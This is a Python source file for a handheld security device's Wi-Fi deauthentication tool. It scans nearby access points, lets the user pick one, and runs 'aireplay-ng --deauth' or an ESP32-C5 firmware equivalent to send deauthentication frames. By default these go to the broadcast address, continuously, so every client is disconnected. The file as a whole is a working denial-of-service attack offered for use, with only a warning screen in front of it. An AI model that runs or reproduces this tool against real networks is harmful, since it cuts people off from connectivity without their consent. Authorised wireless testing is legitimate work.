from __future__ import annotations
from flint.core.i18n import N_, tr
import threading
import time
from typing import Any, Callable

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.prefs import PrefsStore
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.display.theme import ERROR, SUCCESS, INFO
from flint.ui.monitor_source_gate import MonitorSourceGate
from flint.ui.theme import Theme
from pixie.screens.param_screen import ParamScreen, ParamDef
from flint.ui.key_hints import render_key_hints, render_action_bar, ACTION_BAR_H
from pixie.keys import KEY1, KEY2
from pixie.screens.warning_screen import WarningScreen
from pixie.widgets.scrollable_table import ScrollableTable
from pixie.widgets.progress_bar import ProgressBar
from pixie.widgets.radar_pulse import RadarPulse
from pixie.layout import text_row_height
from tools.wifi._iface import (
    enter_monitor_mode,
    exit_monitor_mode,
    monitor_source_ready,
    resolve_monitor_iface,
    run_c5_channel_sweep,
    run_onboard_channel_sweep,
)

# AP-picker table columns (SSID, BSSID, channel) and widths (px) for the 320px
# canvas minus padding/scrollbar.
_AP_COLUMNS = [N_('SSID'), N_('BSSID'), N_('CH')]
_AP_COL_WIDTHS = [150, 118, 28]
# Matches ScrollableTable's own per-row height so the scroll clamp below can
# work out how many rows are visible (it reserves one row for the header).
_SCAN_ROW_H = text_row_height(Theme().font_size_xs)
# AP picker runs in two phases: sweep quietly for this many seconds while a
# radar animation plays (no list churn on screen → no lag, and the single C5
# serial link isn't fighting a per-frame table rebuild), then freeze the
# results into a static, scrollable list the user picks from. See ADR-0043.
_SCAN_DURATION_S = 8.0


class _DeauthParamScreen(ParamScreen):
    """Deauth's config form, with an extra "Scan" action on the second slot
    (number key 5) that opens the AP picker so the user never has to type the
    AP MAC. The submit action on the first slot and all field navigation are
    unchanged from ParamScreen/FormScreenBase."""

    def _action_labels(self) -> "list[str] | None":
        base = super()._action_labels()
        if base is None:  # no keyboard: no number-key slots (ADR-0022)
            return None
        return base + [tr('Scan')]

    def on_key(self, key: str) -> "str | tuple | None":
        if key == KEY2 and self._has_keyboard:
            return "SCAN"
        return super().on_key(key)

# Custom flat header (title text at y=3, no gradient chrome); height derived
# from font metrics instead of a hand-picked literal (ADR-0020). Theme(), not
# pixie.tokens.TEXT_SIZE, is the source here — raw_color_guard bans tools/
# from importing raw tokens directly (Theme.font_size_xs == TEXT_SIZE["xs"]).
_HEADER_H = 3 + text_row_height(Theme().font_size_xs)


@flint_tool
class WifiDeauth(NavigationMixin):
    id = "wifi_deauth"
    name = N_('DEAUTH')
    category = N_('WiFi')
    icon = chr(0xF0E7)  # fa-bolt
    help_text = N_('Sends 802.11 deauthentication frames to disconnect clients.\n\n# Controls\n▲▼      Select target\nOK      Start / stop attack\nESC     Exit\n')
    dependencies = [Dependency(name="aireplay-ng", required=True)]

    cli_params: list[ParamDef] = [
        ParamDef(key="bssid", label=tr('AP MAC'), type="string", default=""),
        ParamDef(key="client", label=tr('Client'), type="string", default=""),
        ParamDef(key="count", label=tr('Count'), type="int", default=0, min=0, max=9999),
        ParamDef(key="iface", label=tr('Iface'), type="string", default="wlan0mon"),
    ]

    def __init__(self) -> None:
        self._gate = MonitorSourceGate()
        self._running = False
        self._packets = 0
        self._error: str | None = None
        self._param_screen: ParamScreen | None = None
        self._ctx: Any = None
        self._warning = WarningScreen()
        self._mon_iface: str | None = None
        # "onboard" (nexmon) can't send attack frames at all on this chip —
        # see MonitorSourceGate's own docstring for why — so unlike every
        # other MonitorSourceGate user, this tool treats that one source as
        # unsupported itself rather than letting the gate call it "ready".
        # Cached once per CONFIG entry (not re-read every render frame —
        # PrefsStore.load() hits disk) by _enter_config()/init() below.
        self._source: str = "dongle"
        # AP picker (SCAN view): a short beacon sweep over the configured
        # monitor source, so the user picks the target AP from a list instead
        # of typing its MAC. Fully torn down before the attack runs (the attack
        # sets up its own monitor session).
        self._scan_thread: threading.Thread | None = None
        self._scan_stop = threading.Event()
        self._scan_aps: list[dict] = []
        self._scan_cursor = 0
        self._scan_scroll = 0
        self._scan_error: str | None = None
        self._scan_table: ScrollableTable | None = None
        # "scanning" = sweep running + radar animation; "results" = frozen list.
        self._scan_phase: str = "scanning"
        self._scan_deadline: float = 0.0

    def init(self, ctx: Any) -> None:
        self._gate.check(ctx)
        self._ctx = ctx
        self._source = PrefsStore.load().monitor_source
        self._warning = WarningScreen()
        self._nav_init("CONFIG")
        self._running = False
        self._packets = 0
        self._error = None
        self._param_screen = None
        self._mon_iface = None

    def deinit(self, ctx: Any) -> None:
        self._running = False
        self._stop_ap_scan()
        self._stop_monitor_mode(ctx)
        self._ctx = None

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._running:
            emit({"type": "line", "text": "deauth attack is already running"})
            return
        if PrefsStore.load().monitor_source == "onboard":
            emit({"type": "line", "text": "onboard Wi-Fi can't send attack frames — switch monitor source to USB Dongle or ESP32-C5 Slave"})
            return
        if not monitor_source_ready(ctx):
            emit({"type": "line", "text": "monitor mode not available"})
            return

        self._ctx = ctx
        self._enter_config(ctx)
        assert self._param_screen is not None
        for key in ("bssid", "client", "count", "iface"):
            if key in args:
                self._param_screen.set_value(key, args[key])

        self._running = True
        self._packets = 0
        self._error = None
        threading.Thread(target=self._attack_worker, daemon=True).start()

        v = self._param_screen.values
        bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
        emit({"type": "line", "text": f"deauth starting: bssid={bssid} iface={v.get('iface')}"})

        reported = 0
        while self._running and not should_stop():
            if self._packets != reported:
                emit({"type": "line", "text": f"packets: {self._packets}"})
                reported = self._packets
            time.sleep(0.5)

        self._running = False
        error = self._error
        if error:
            emit({"type": "line", "text": f"error: {error}"})
        emit({"type": "result", "data": {"packets": self._packets}})

    def render(self, c: ScaledDraw, img, theme=None) -> None:
        if self._gate.blocked:
            self._gate.render(c, img, theme or Theme())
            return
        _t = theme or Theme()
        c.rectangle([0, 0, img.width, img.height], fill=_t.bg)
        if self._source == "onboard":
            self._render_onboard_unsupported(c, img, _t)
            return
        if not self._warning.acknowledged:
            self._warning.render(c, img, _t)
            return
        if self.current_view == "CONFIG":
            self._render_config(c, img, _t)
        elif self.current_view == "SCAN":
            self._render_scan(c, img, _t)
        else:
            self._render_status(c, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self._gate.blocked:
            return self._gate.on_key(ctx, key)
        if self._source == "onboard":
            return "BACK" if key == "BACK" else None
        if not self._warning.acknowledged:
            result = self._warning.on_key(key)
            if result == "BACK":
                return "BACK"
            if self._warning.acknowledged:
                self._enter_config(ctx)
            return None
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        elif self.current_view == "SCAN":
            return self._on_key_scan(ctx, key)
        else:
            return self._on_key_status(ctx, key)

    # ------------------------------------------------------------------
    # Internal: state transitions
    # ------------------------------------------------------------------

    def _enter_config(self, ctx: Any) -> None:
        # The iface field only genuinely matters for the dongle path, where
        # aireplay-ng needs a real monitor-mode interface name. For the C5
        # slave and onboard nexmon the attack is routed by monitor source
        # inside the HAL (enter_monitor_mode() ignores this name and returns
        # the "c5"/"wlan0" pseudo-interface), so showing the system NIC list
        # here — which made the field default to "eth0" on the C5 — was just
        # misleading. Show the honest pseudo-interface for those sources.
        if self._source == "c5":
            ifaces = ["c5"]
            default_iface = "c5"
        elif self._source == "onboard":
            ifaces = ["wlan0"]
            default_iface = "wlan0"
        else:
            ifaces = ctx.hal.sys_net_interfaces() or ["wlan0mon"]
            fallback_iface = ifaces[0] if ifaces else "wlan0mon"
            default_iface = resolve_monitor_iface(ctx, fallback_iface)

        self._param_screen = _DeauthParamScreen(
            title=tr('Deauth'),
            params=[
                ParamDef(
                    key="bssid", label=tr('AP MAC'), type="string", default="",
                    description=tr('Target AP BSSID (empty = broadcast)'),
                ),
                ParamDef(
                    key="client", label=tr('Client'), type="string", default="",
                    description=tr('Client MAC for targeted deauth (empty = all)'),
                ),
                ParamDef(
                    key="count", label=tr('Count'), type="int", default=0,
                    min=0, max=9999,
                    description=tr('Packets to send (0 = continuous)'),
                ),
                ParamDef(
                    key="iface", label=tr('Iface'), type="iface",
                    default=default_iface, choices=ifaces,
                    description=tr('Monitor-mode interface'),
                ),
            ],
        )

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            self._nav_push("STATUS")
            self._running = True
            self._packets = 0
            self._error = None
            threading.Thread(target=self._attack_worker, daemon=True).start()
        elif result == "SCAN":
            self._start_ap_scan(ctx)
        elif result == "BACK" or key == "BACK":
            return "BACK"
        return None

    # ------------------------------------------------------------------
    # AP picker (SCAN view)
    # ------------------------------------------------------------------

    def _start_ap_scan(self, ctx: Any) -> None:
        # Make sure any previous sweep is fully torn down first, so two sweeps
        # never share the single C5 serial link (also the Rescan path).
        self._stop_ap_scan()
        self._scan_aps = []
        self._scan_cursor = 0
        self._scan_scroll = 0
        self._scan_error = None
        self._scan_table = None
        self._scan_phase = "scanning"
        self._scan_deadline = time.monotonic() + _SCAN_DURATION_S
        self._scan_stop = threading.Event()
        if self.current_view != "SCAN":
            self._nav_push("SCAN")
        self._scan_thread = threading.Thread(
            target=self._scan_worker, args=(ctx,), daemon=True
        )
        self._scan_thread.start()

    def _scan_tick(self) -> None:
        """Flip from the scanning animation to the frozen results list once the
        scan window elapses. Called from render()/on_key() — never blocks."""
        if self._scan_phase == "scanning" and time.monotonic() >= self._scan_deadline:
            self._finish_scan()

    def _finish_scan(self) -> None:
        """Stop the sweep (non-blocking — the worker tears its own monitor
        session down) and freeze the results, strongest signal first."""
        self._scan_stop.set()
        aps = list(self._scan_aps)
        aps.sort(key=lambda ap: ap.get("rssi", -999), reverse=True)
        self._scan_aps = aps
        self._scan_cursor = 0
        self._scan_scroll = 0
        self._scan_phase = "results"

    def _scan_worker(self, ctx: Any) -> None:
        """Collect nearby APs from beacons over the configured monitor source.

        Mirrors beacon_monitor.py's worker (same enter/exit + per-source sweep)
        — the beacon-capture path is already proven over the C5 (Device Finder
        and Beacon Monitor use it). Its own monitor session is fully torn down
        in the finally block; _stop_ap_scan() joins this thread before the
        attack starts so the two never share the single C5 serial link.
        """
        mon_iface = None
        seen: dict[str, dict] = {}

        def on_beacon(ap: dict) -> None:
            bssid = ap.get("bssid", "")
            if bssid:
                seen[bssid] = ap
                self._scan_aps = list(seen.values())

        def on_hop_error(exc: Exception) -> None:
            self._scan_error = f"Channel hop: {exc}"
            self._scan_stop.set()

        try:
            mon_iface = enter_monitor_mode(ctx, "wlan0mon")
            source = PrefsStore.load().monitor_source
            if source == "onboard":
                run_onboard_channel_sweep(ctx, mon_iface, on_beacon, self._scan_stop.is_set, on_hop_error)
            elif source == "c5":
                run_c5_channel_sweep(ctx, mon_iface, on_beacon, self._scan_stop.is_set, on_hop_error)
            else:
                ctx.hal.wifi_sniff_beacons(mon_iface, on_beacon, self._scan_stop.is_set)
        except Exception as e:
            self._scan_error = str(e)
        finally:
            if mon_iface is not None and ctx is not None:
                try:
                    exit_monitor_mode(ctx, mon_iface)
                except Exception:
                    pass

    def _stop_ap_scan(self) -> None:
        """Signal the scan worker to stop and wait for it to tear its monitor
        session down, so a following attack gets the serial link cleanly."""
        self._scan_stop.set()
        thread = self._scan_thread
        if thread is not None and thread.is_alive():
            thread.join(timeout=3.0)
        self._scan_thread = None

    def _on_key_scan(self, ctx: Any, key: str) -> str | None:
        self._scan_tick()
        if key == "BACK":
            self._stop_ap_scan()
            return self._nav_pop()
        if self._scan_phase == "scanning":
            # OK / Skip ends the wait early, showing whatever was found so far.
            if key in ("OK", KEY1):
                self._finish_scan()
            return None
        # Results phase: scroll the frozen list and pick, or rescan.
        if key == KEY2:
            self._start_ap_scan(ctx)
            return None
        aps = list(self._scan_aps)
        if not aps:
            return None
        if self._scan_cursor >= len(aps):
            self._scan_cursor = len(aps) - 1
        if key == "UP":
            self._scan_cursor = max(0, self._scan_cursor - 1)
        elif key == "DOWN":
            self._scan_cursor = min(len(aps) - 1, self._scan_cursor + 1)
        elif key in ("OK", KEY1):
            chosen = aps[self._scan_cursor]
            bssid = chosen.get("bssid", "")
            if bssid and self._param_screen is not None:
                self._param_screen.set_value("bssid", bssid)
            self._stop_ap_scan()
            return self._nav_pop()
        return None

    def _render_scan(self, c: ScaledDraw, img, _t: Theme) -> None:
        self._scan_tick()
        if self._scan_phase == "scanning":
            self._render_scanning(c, img, _t)
        else:
            self._render_results(c, img, _t)

    def _render_scanning(self, c: ScaledDraw, img, _t: Theme) -> None:
        """Phase 1: radar animation + a progress bar toward the scan deadline,
        and a live count. No list is drawn yet, so nothing churns on screen."""
        self._render_header(c, img, tr('SCANNING'), _t)
        font_sm = _default_font(_t.font_size_xs)
        caps = self._ctx.capabilities if self._ctx else None
        y = _HEADER_H + 6

        if self._scan_error:
            c.text((4, y), tr('ERR: {value_0}').format(value_0=self._scan_error[:44]), fill=ERROR, font=font_sm)
            render_action_bar(
                c, img, [tr('Skip')],
                base_centers=caps.action_slot_centers if caps else None,
                key_labels=caps.action_slot_key_labels if caps else None,
            )
            return

        radar_h = 58
        RadarPulse(phase=(time.monotonic() * 0.6) % 1.0, outward=True).render(
            c, img, (img.width // 2 - radar_h // 2, y, radar_h, radar_h)
        )
        bar_y = y + radar_h + 4
        remaining = max(0.0, self._scan_deadline - time.monotonic())
        frac = 1.0 - (remaining / _SCAN_DURATION_S if _SCAN_DURATION_S else 0.0)
        ProgressBar(fraction=frac).render(c, img, (20, bar_y, img.width - 40, 6))
        count = tr('Found {n} networks...').format(n=len(self._scan_aps))
        c.text((20, bar_y + 11), count, fill=_t.muted, font=font_sm)
        render_action_bar(
            c, img, [tr('Skip')],
            base_centers=caps.action_slot_centers if caps else None,
            key_labels=caps.action_slot_key_labels if caps else None,
        )

    def _render_results(self, c: ScaledDraw, img, _t: Theme) -> None:
        """Phase 2: the frozen, scrollable AP list. Nothing mutates it now, so
        scrolling stays smooth and the serial link is idle."""
        self._render_header(c, img, tr('PICK TARGET AP'), _t)
        font_sm = _default_font(_t.font_size_xs)
        caps = self._ctx.capabilities if self._ctx else None
        aps = list(self._scan_aps)
        y = _HEADER_H + 6

        def _results_bar() -> None:
            render_action_bar(
                c, img, [tr('Use'), tr('Rescan')],
                base_centers=caps.action_slot_centers if caps else None,
                key_labels=caps.action_slot_key_labels if caps else None,
            )

        if not aps:
            c.text((4, y), tr('No networks found.'), fill=_t.muted, font=font_sm)
            c.text((4, y + 14), tr('Move closer and rescan.'), fill=_t.muted, font=font_sm)
            _results_bar()
            return

        if self._scan_cursor >= len(aps):
            self._scan_cursor = len(aps) - 1
        rows = []
        for ap in aps:
            ssid = (ap.get("ssid") or tr('<hidden>'))[:18]
            bssid = str(ap.get("bssid", ""))
            ch = str(ap.get("channel", "") or "")
            rows.append([ssid, bssid, ch])

        rect_h = img.height - y - ACTION_BAR_H - 1
        # Keep the selected row visible (ScrollableTable draws from
        # scroll_offset and does not auto-follow the selection).
        max_rows = max(1, (rect_h - _SCAN_ROW_H) // _SCAN_ROW_H)
        if self._scan_cursor < self._scan_scroll:
            self._scan_scroll = self._scan_cursor
        elif self._scan_cursor >= self._scan_scroll + max_rows:
            self._scan_scroll = self._scan_cursor - max_rows + 1

        self._scan_table = ScrollableTable(
            columns=[tr(col) for col in _AP_COLUMNS],
            col_widths=_AP_COL_WIDTHS,
            rows=rows,
            selected_index=self._scan_cursor,
            scroll_offset=self._scan_scroll,
        )
        self._scan_table.render(c, img, (4, y, img.width - 8, rect_h))
        _results_bar()

    def _on_key_status(self, ctx: Any, key: str) -> str | None:
        if key == "OK":
            if self._running:
                self._running = False
            else:
                return self._nav_pop()
        elif key == "BACK":
            self._running = False
            return self._nav_pop()
        return None

    # ------------------------------------------------------------------
    # argv construction (testable without running a thread)
    # ------------------------------------------------------------------

    def _build_argv(self) -> list[str]:
        if self._param_screen is None:
            return []
        v = self._param_screen.values
        bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
        client = str(v.get("client", "")).strip()
        count = str(v.get("count", 0))
        iface = self._mon_iface or str(v.get("iface", "wlan0mon"))

        argv = ["aireplay-ng", "--deauth", count, "-a", bssid]
        if client:
            argv += ["-c", client]
        argv.append(iface)
        return argv

    def _stop_monitor_mode(self, ctx: Any) -> None:
        """Hand the dongle back to managed mode. aireplay-ng needs an
        interface already in monitor mode — handing it a managed-mode
        interface makes it fall back to its own raw ioctl(SIOCSIWMODE),
        which races NetworkManager for ownership and either hangs or fails
        with "Device or resource busy" (confirmed on hardware). Mirrors
        device_finder.py / station_scan.py's enter_monitor_mode() use."""
        if self._mon_iface is not None and ctx is not None:
            try:
                exit_monitor_mode(ctx, self._mon_iface)
            except Exception:
                pass
            self._mon_iface = None

    # ------------------------------------------------------------------
    # Worker thread
    # ------------------------------------------------------------------

    def _attack_worker(self) -> None:
        if self._param_screen is None:
            self._running = False
            return
        if self._source == "onboard":
            # Belt-and-suspenders: the CONFIG/STATUS screens already refuse
            # to let this tool run at all while onboard is selected (see
            # render()/on_key() above), so reaching here would mean the
            # user somehow started the worker anyway (or switched source in
            # Settings mid-run, in another screen, without this one
            # noticing). Fail loudly rather than attempt a nexmon swap that
            # would "succeed" and then send nothing.
            self._error = "onboard Wi-Fi can't send attack frames — switch monitor source to USB Dongle or ESP32-C5 Slave"
            self._running = False
            return
        iface = str(self._param_screen.values.get("iface", "wlan0mon"))
        try:
            self._mon_iface = enter_monitor_mode(self._ctx, iface)
        except Exception as e:
            self._error = str(e)
            self._running = False
            return

        if self._mon_iface == "c5":
            self._c5_attack_worker()
        else:
            self._dongle_attack_worker()

    def _dongle_attack_worker(self) -> None:
        argv = self._build_argv()
        if not argv:
            self._running = False
            self._stop_monitor_mode(self._ctx)
            return
        try:
            def _on_line(line: str) -> None:
                self._packets += line.count("DeAuth")

            self._ctx.hal.sys_spawn(argv, _on_line, lambda: not self._running)
        except Exception as e:
            self._error = str(e)
        finally:
            self._running = False
            self._stop_monitor_mode(self._ctx)

    def _c5_attack_worker(self) -> None:
        """Same attack, run by the ESP32-C5 slave's own firmware instead of
        aireplay-ng — see wifi_c5_start_deauth() in flint/hal/base.py. The
        slave does the actual sending; this thread just starts it, polls
        its running-total heartbeat into self._packets for the STATUS
        screen, and stops it again when the user does (or the requested
        finite count, if any, is reached)."""
        if self._param_screen is None:
            self._running = False
            self._stop_monitor_mode(self._ctx)
            return
        v = self._param_screen.values
        bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
        client = str(v.get("client", "")).strip() or "FF:FF:FF:FF:FF:FF"
        try:
            count_limit = int(v.get("count", 0) or 0)
        except (TypeError, ValueError):
            count_limit = 0

        try:
            self._ctx.hal.wifi_c5_start_deauth(bssid, client)
        except Exception as e:
            self._error = str(e)
            self._running = False
            self._stop_monitor_mode(self._ctx)
            return

        try:
            while self._running:
                count = self._ctx.hal.wifi_c5_deauth_count()
                if count is not None:
                    self._packets = count
                    if count_limit > 0 and count >= count_limit:
                        break
                time.sleep(0.3)
        except Exception as e:
            self._error = str(e)
        finally:
            try:
                self._ctx.hal.wifi_c5_stop_deauth()
            except Exception:
                pass  # best-effort — _stop_monitor_mode below also sends STOP
            self._running = False
            self._stop_monitor_mode(self._ctx)

    # ------------------------------------------------------------------
    # Rendering
    # ------------------------------------------------------------------

    def _render_header(self, c: ScaledDraw, img, title: str, _t: Theme) -> None:
        font = _default_font(_t.font_size_xs)
        c.rectangle([0, 0, img.width, _HEADER_H], fill=_t.status_bg)
        c.text((4, 3), title, fill=_t.accent, font=font)

    def _render_onboard_unsupported(self, c: ScaledDraw, img, _t: Theme) -> None:
        self._render_header(c, img, tr('DEAUTH'), _t)
        font_sm = _default_font(_t.font_size_xs)
        warning_lines = [
            tr('Onboard Wi-Fi cannot send'),
            tr('deauth frames on this chip.'),
        ]
        guidance_lines = [
            tr('Switch monitor source to'),
            tr('USB Dongle or ESP32-C5 Slave:'),
            tr('Wi-Fi > Settings > Monitor'),
        ]
        y = _HEADER_H + 10
        for line in warning_lines:
            c.text((4, y), line, fill=ERROR, font=font_sm)
            y += 13
        y += 6
        for line in guidance_lines:
            c.text((4, y), line, fill=_t.fg, font=font_sm)
            y += 13
        render_key_hints(c, img, [("ESC", tr('Back'))], text_color=_t.muted)

    def _render_config(self, c: ScaledDraw, img, _t: Theme) -> None:
        self._render_header(c, img, tr('DEAUTH'), _t)
        if self._param_screen is not None:
            self._param_screen.render(c, img, _t)

    def _render_status(self, c: ScaledDraw, img, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_xs)
        self._render_header(c, img, tr('DEAUTH'), _t)

        y = _HEADER_H + 6
        status_color = INFO if self._running else _t.muted
        status_text = tr('RUNNING') if self._running else tr('STOPPED')
        c.text((4, y), tr('Status: {status_text}').format(status_text=status_text), fill=status_color, font=font_sm)
        y += 14

        if self._param_screen:
            v = self._param_screen.values
            bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
            client = str(v.get("client", "")).strip()
            iface = str(v.get("iface", ""))
            c.text((4, y), tr('AP:     {bssid}').format(bssid=bssid), fill=_t.fg, font=font_sm)
            y += 13
            if client:
                c.text((4, y), tr('Client: {client}').format(client=client), fill=_t.fg, font=font_sm)
                y += 13
            c.text((4, y), tr('Iface:  {iface}').format(iface=iface), fill=_t.muted, font=font_sm)
            y += 13

        c.text((4, y), tr('Packets: {value_0}').format(value_0=self._packets), fill=SUCCESS, font=font_sm)
        y += 13

        if self._error:
            c.text((4, y), tr('ERR: {value_0}').format(value_0=self._error[:44]), fill=ERROR, font=font_sm)

        hint = [("OK", tr('Stop'))] if self._running else [("OK", tr('Back'))]
        render_key_hints(c, img, hint, text_color=_t.muted)
